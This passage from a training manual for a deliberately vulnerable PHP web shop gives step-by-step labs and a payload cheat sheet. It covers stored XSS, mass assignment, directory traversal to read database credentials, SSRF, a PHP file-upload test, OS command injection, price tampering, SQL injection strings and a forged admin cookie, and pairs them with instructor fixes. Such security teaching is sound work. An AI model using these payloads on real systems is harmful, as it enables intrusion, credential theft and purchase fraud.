| **Where** | `user/profile.php` → `admin/user_detail.php?id=` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Login as `user` |
| 2 | **My Profile** → Bio field: `<script>alert('Admin XSS')</script>` |
| 3 | Save profile |
| 4 | Logout — login as `admin` / `admin123` (or use Lab 11 cookie) |
| 5 | Go to **Admin** → **Users** (Customer Registry) |
| 6 | Click **eye** icon on user row |
| 7 | Page `user_detail.php` loads → **alert runs** |

#### Success checklist

- [ ] Script executed when admin viewed bio  
- [ ] You explained impact: steal admin session, etc.

---

### Lab 16 — Mass assignment (register as admin)

| | |
|---|---|
| **Objective** | Create account with `role=admin` in POST body |
| **Difficulty** | Medium |
| **Time** | 20 minutes |
| **Where** | `user/register.php` — POST `role` |
| **Prerequisites** | Burp Section 2 |

#### Steps — Burp (required)

| Step | Action |
|------|--------|
| 1 | Open register page — fill all fields with test data |
| 2 | **Intercept on** → Submit form |
| 3 | Burp shows POST to `register.php` |
| 4 | At end of body add: `&role=admin` |
| 5 | Forward request |
| 6 | Login as new user |
| 7 | phpMyAdmin → `users` table → confirm `role` = **admin** |

#### Success checklist

- [ ] New user has admin role in database  
- [ ] You understand: never trust client-sent `role` field

---

## Section 6 — Advanced labs (17–24)

---

### Lab 17 — Broken access control (admin as normal user)

| | |
|---|---|
| **Objective** | Open admin dashboard while logged in only as `user` |
| **Difficulty** | Medium |
| **Time** | 5 minutes |
| **Where** | `admin/index.php` (and other `admin/*.php`) |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Login: `user` / `user123` only |
| 2 | Open: `http://localhost/ACEP%20VWA%20Lab/admin/index.php` |
| 3 | Dashboard loads — code checks login, **not** admin role |

#### Success checklist

- [ ] Admin UI visible as non-admin user

---

### Lab 18 — Directory traversal (read files)

| | |
|---|---|
| **Objective** | Read `config/db.php` by escaping the manuals folder |
| **Difficulty** | Medium |
| **Time** | 15 minutes |
| **Where** | `view_manual.php?file=` (linked from the store) |

This is the store’s **product manual viewer** — not a separate lab page. You find it the same way a customer would.

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open any product, e.g. `{LAB_BASE_URL}products/product.php?id=1` |
| 2 | Click **View product manual** (under the description) |
| 3 | URL looks like: `view_manual.php?file=product-1.txt` — manual text loads |
| 4 | Change `file=` to traverse up and read config: |

```
{LAB_BASE_URL}view_manual.php?file=../../config/db.php
```

| Step | Action |
|------|--------|
| 5 | Page shows database host, username, and password from `db.php` |
| 6 | (Windows) Try: `file=..\..\..\..\Windows\win.ini` |

You can also reach manuals from **Support → Product Manuals** in the footer.

#### Why `../` works

The server builds: `manuals/` + whatever you send in `file=`.  
`../../config/db.php` walks **out** of `manuals/` into `config/db.php`.

#### Success checklist

- [ ] Found the feature from a **product page** (not only from the guide URL)  
- [ ] Sensitive file contents visible  
- [ ] You used `../` to escape the manuals folder

---

### Lab 19 — SSRF (server fetches URL)

| | |
|---|---|
| **Objective** | Make **server** request internal URL |
| **Difficulty** | Hard |
| **Time** | 20 minutes |
| **Where** | `admin/fetch_image.php?url=` |
| **Prerequisites** | Admin access (Lab 01 or 11) |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Login as admin |
| 2 | Admin → **Image Fetch** (or open `admin/fetch_image.php`) |
| 3 | URL: `http://127.0.0.1/` → **Fetch** |
| 4 | Page shows **HTTP status**, **content-type**, and **response preview** (HTML/text from localhost) |
| 5 | Try: `http://127.0.0.1/ACEP%20VWA%20Lab/` to fetch your own shop homepage via the server |

You will **not** see an image for `127.0.0.1` — that URL returns HTML. The lab success is the **response preview box** proving the **server** fetched the URL, not your browser.

#### Other targets (optional)

| URL | Purpose |
|-----|---------|
| `http://127.0.0.1/` | Local web server default page |
| `http://127.0.0.1/ACEP%20VWA%20Lab/` | Same app fetched server-side |
| `http://169.254.169.254/` | Cloud metadata (may fail offline — still proves outbound request) |

#### Success checklist

- [ ] Server accessed internal/local URL  
- [ ] Response preview shows HTML or body text (not a broken image icon)  
- [ ] You explained SSRF risk (scan internal network)

---

### Lab 20 — Unrestricted file upload (web shell)

| | |
|---|---|
| **Objective** | Upload `.php` and execute it |
| **Difficulty** | Hard |
| **Time** | 30 minutes |
| **Where** | `admin/file_manager.php` → `/uploads/` |
| **Warning** | **Your VM only.** Delete file after lab. |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Create file `shell.php`: `<?php echo "LAB_OK"; ?>` |
| 2 | Admin → **File Manager** → upload `shell.php` |
| 3 | Click link to uploaded file |
| 4 | URL like: `http://localhost/ACEP%20VWA%20Lab/uploads/shell.php` |
| 5 | Page shows `LAB_OK` → PHP executed |

#### Success checklist

- [ ] `.php` uploaded and executed  
- [ ] File deleted after exercise

---

### Lab 21 — OS command injection

| | |
|---|---|
| **Objective** | Run `whoami` via ping tool |
| **Difficulty** | Hard |
| **Time** | 20 minutes |
| **Where** | `admin/network_tools.php` — POST `host` |

#### Steps — Browser (Windows XAMPP)

| Step | Action |
|------|--------|
| 1 | Admin → **Network Diagnostics** |
| 2 | Tool: **Ping** |
| 3 | Host field: `127.0.0.1 & whoami` |
| 4 | Click **Execute** |
| 5 | Console shows ping + **whoami** output |

#### Linux host field

```
127.0.0.1; whoami
```

#### Success checklist

- [ ] Extra command output visible  
- [ ] You identified injection character: `&` or `;`

---

### Lab 22 — Price tampering (checkout)

| | |
|---|---|
| **Objective** | Place order with total **₹1** instead of real price |
| **Difficulty** | Medium |
| **Time** | 20 minutes |
| **Where** | `cart/checkout.php` — hidden POST `total` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Login as `user` |
| 2 | Add expensive item to cart |
| 3 | Go to **Checkout** |
| 4 | Press **F12** → **Elements** → find `<input name="total"` |
| 5 | Double-click `value` → change to `1` |
| 6 | Fill address/phone → **Finalize Order** |
| 7 | Check order success / My Orders — total stored as **1** |

#### Steps — Burp

| Step | Action |
|------|--------|
| 1 | Intercept POST `place_order` |
| 2 | Change `total=1` |
| 3 | Forward |

#### Success checklist

- [ ] Order saved with tampered total  
- [ ] Server trusted client-side price

---

### Lab 23 — Price tampering (add to cart)

| | |
|---|---|
| **Objective** | Add product to cart at **fake price** |
| **Difficulty** | Medium |
| **Time** | 15 minutes |
| **Where** | POST `cart/add.php` — field `price` |

#### Steps — Burp

| Step | Action |
|------|--------|
| 1 | On product page, click Add to cart (intercept on) |
| 2 | Capture POST to `cart/add.php` |
| 3 | Change `price=0.01` |
| 4 | Forward |
| 5 | Open cart — line item shows **0.01** price |

#### Success checklist

- [ ] Cart uses attacker-supplied price

---

### Lab 24 — Negative quantity (business logic)

| | |
|---|---|
| **Objective** | Break cart math with negative quantity |
| **Difficulty** | Easy |
| **Time** | 10 minutes |
| **Where** | `cart/cart.php` — POST `quantity` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Add item to cart |
| 2 | Open cart |
| 3 | Change quantity to `-5` |
| 4 | Click update (refresh icon) |
| 5 | Observe negative or zero **subtotal/total** |

#### Success checklist

- [ ] Server accepted negative quantity  
- [ ] You explained missing server-side validation

---

## Section 7 — Payload cheat sheet

### SQL injection

```sql
-- Login
admin' --
' OR '1'='1' --

-- Lab 09 UNION on product.php?id= (numeric — no quotes)
-1 UNION SELECT 1,2,3,4,5,6,7,8
-1 UNION SELECT 1,VERSION(),3,4,5,6,7,8

-- Shop blind time (MariaDB/Kali — nested SELECT required)
filter=(SELECT 1 FROM (SELECT SLEEP(5))x)
-- Or on q (use # comment):
' AND (SELECT 1 FROM (SELECT SLEEP(5))x) AND '1'='1#

-- Product id (Lab 06 — boolean / OR on product.php?id=)
8 AND 1=1
8 AND 1=2
999 OR 1=1

-- Track order (Lab 06b)
1 OR 1=1
```

### XSS

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<img src=x onerror=alert('Stored XSS')>
```

### Auth / access

```
Cookie: acep_auth=MXxhZG1pbnxhZG1pbg==
redirect=https://example.com
&role=admin

-- Lab 12 OTP bypass (edit Burp RESPONSE from otp_verify.php):
{"success":true,"valid":true,"otp_valid":true,"message":"OTP verified"}
```

### Server-side

```
../../config/db.php
127.0.0.1 & whoami
http://127.0.0.1/
```

---

## Section 8 — Troubleshooting FAQ

| Problem | What to do |
|---------|------------|
| Blank white page | Start Apache + MySQL in XAMPP |
| Connection failed | MySQL not running |
| UNION only in page title | Look at **product cards**; use **8** columns |
| Cookie admin fails | **Logout** first; cookie value = base64 |
| Reset token invalid | Optional page `forgot_password.php` — not a numbered lab |
| IDOR no orders | Re-run Kali setup script, or reload any page (auto-seed); check `sql/sample_orders.sql` |
| Burp shows no traffic | Browser proxy 127.0.0.1:8080 |
| Shop very slow | Remove `SLEEP` from URL; use plain `shop.php` |
| Icons missing | Ensure `assets/vendor/` folder exists in project |
| Admin tools 404 | Login admin or use cookie Lab 11 |

---

## Lab progress tracker (print this)

| Lab | Name | Browser ✓ | Burp ✓ | Date |
|-----|------|-----------|--------|------|
| 01 | Login SQLi | | | |
| 02 | MD5 | | | |
| 03 | Open redirect | | | |
| 04 | Shop SQLi | | | |
| 05 | Reflected XSS | | | |
| 06 | Product SQLi | | | |
| 06b | Track order SQLi | | | |
| 07 | Stored XSS review | | | |
| 08 | User enumeration | | | |
| 09 | UNION SQLi | | | |
| 10 | Blind SQLi | | | |
| 11 | Cookie bypass | | | |
| 12 | OTP bypass (Burp JSON) | | | |
| 13 | IDOR orders | | | |
| 14 | IDOR API | | | |
| 15 | Admin XSS | | | |
| 16 | Mass assignment | | | |
| 17 | Admin BAC | | | |
| 18 | LFI | | | |
| 19 | SSRF | | | |
| 20 | File upload | | | |
| 21 | Command injection | | | |
| 22 | Checkout tamper | | | |
| 23 | Cart price tamper | | | |
| 24 | Negative qty | | | |

---


---

# Part 2 — Instructor reference

## Route map (every page)

### Storefront
- `/index.php`
- `/products/shop.php`
- `/products/product.php?id=<id>`
- `/products/track_order.php`
- `/view_manual.php?file=<name>`

### User
- `/user/login.php`, `/user/register.php`, `/user/forgot_password.php`, `/user/reset_password.php`
- `/user/profile.php`, `/user/orders.php`, `/user/order_detail.php?id=<orderId>`, `/user/logout.php`
- `/user/otp_verify.php` (JSON — Lab 12 OTP check)

### Cart / order
- `/cart/add.php` (POST), `/cart/cart.php`, `/cart/checkout.php` (POST), `/order_success.php?id=<orderId>`

### Admin
- `/admin/index.php`, `/admin/products.php`, `/admin/edit_product.php?id=<id>`, `/admin/orders.php`, `/admin/users.php`
- `/admin/file_manager.php`, `/admin/fetch_image.php?url=<url>`, `/admin/network_tools.php`

### API / lab hub
- `/api/user.php?id=<id>`, `/lab/index.php`
- `/products/product.php?id=` (Lab 06 SQLi + Lab 09 UNION)

---

## Vulnerability index

| Category | Vulnerability | Location |
|---|---|---|
| Injection | SQL Injection (login) | `user/login.php` |
| Injection | SQL Injection (shop filters) | `products/shop.php` (`q`, `category`, `filter`) |
| Injection | SQL Injection (product id) | `products/product.php?id=` |
| Injection | SQLi guest order track | `products/track_order.php?order_id=` |
| XSS | Reflected XSS | `products/shop.php?q=` |
| XSS | Stored XSS (reviews) | `products/product.php` |
| XSS | Stored XSS (admin bio) | `user/profile.php` → `admin/user_detail.php` |
| Auth | Open Redirect | `user/login.php?redirect=` |
| Auth | Weak hashing (MD5) | `user/login.php`, `acep_shop.sql` |
| Auth | OTP bypass (JSON response) | `user/profile.php` → `user/otp_verify.php` |
| Auth | Cookie bypass / hijack | `user/login.php`, `includes/functions.php` |
| Auth | User enumeration | `user/login.php` |
| Access | Broken Access Control (admin) | `admin/*.php` |
| Access | IDOR (orders) | `user/order_detail.php?id=` |
| Access | IDOR (APIs) | `api/*.php` |
| Access | Mass assignment | `user/register.php` POST `role` |
| Server-side | Directory Traversal | `view_manual.php?file=` |
| Server-side | SSRF | `admin/fetch_image.php?url=` |
| Server-side | File Upload | `admin/file_manager.php` |
| Server-side | Command Injection | `admin/network_tools.php` |
| Logic | Price tampering | `cart/checkout.php`, `cart/add.php` |
| Logic | Negative quantities | `cart/cart.php` |

---

## UI / theme sanity check

- Navbar stays readable on scroll; search focus ring is blue.
- Product cards lift on hover; primary buttons are blue (`#0a84ff`).
- Local assets only (`assets/vendor/`) — no CDN required.
- Admin pages match storefront typography and colors.

---

## Production fix summary (instructor)

| Issue | Fix |
|-------|-----|
| SQLi | Prepared statements; allowlists for `sort`, `category` |
| XSS | `htmlspecialchars()` on all output |
| MD5 passwords | `password_hash()` / `password_verify()` |
| Cookie auth | Signed/HttpOnly/Secure session cookies only |
| IDOR | Scope queries to logged-in user ID |
| LFI | Allowlist filenames; block `../` |
| SSRF | Block private IP ranges; allowlist URLs |
| File upload | Block executable extensions; store outside web root |
| Command injection | Never pass input to shell; use PHP APIs |
| Price tampering | Recalculate totals server-side from DB prices |

---

**Disclaimer:** For authorized educational use on systems you own. Never test websites without written permission.

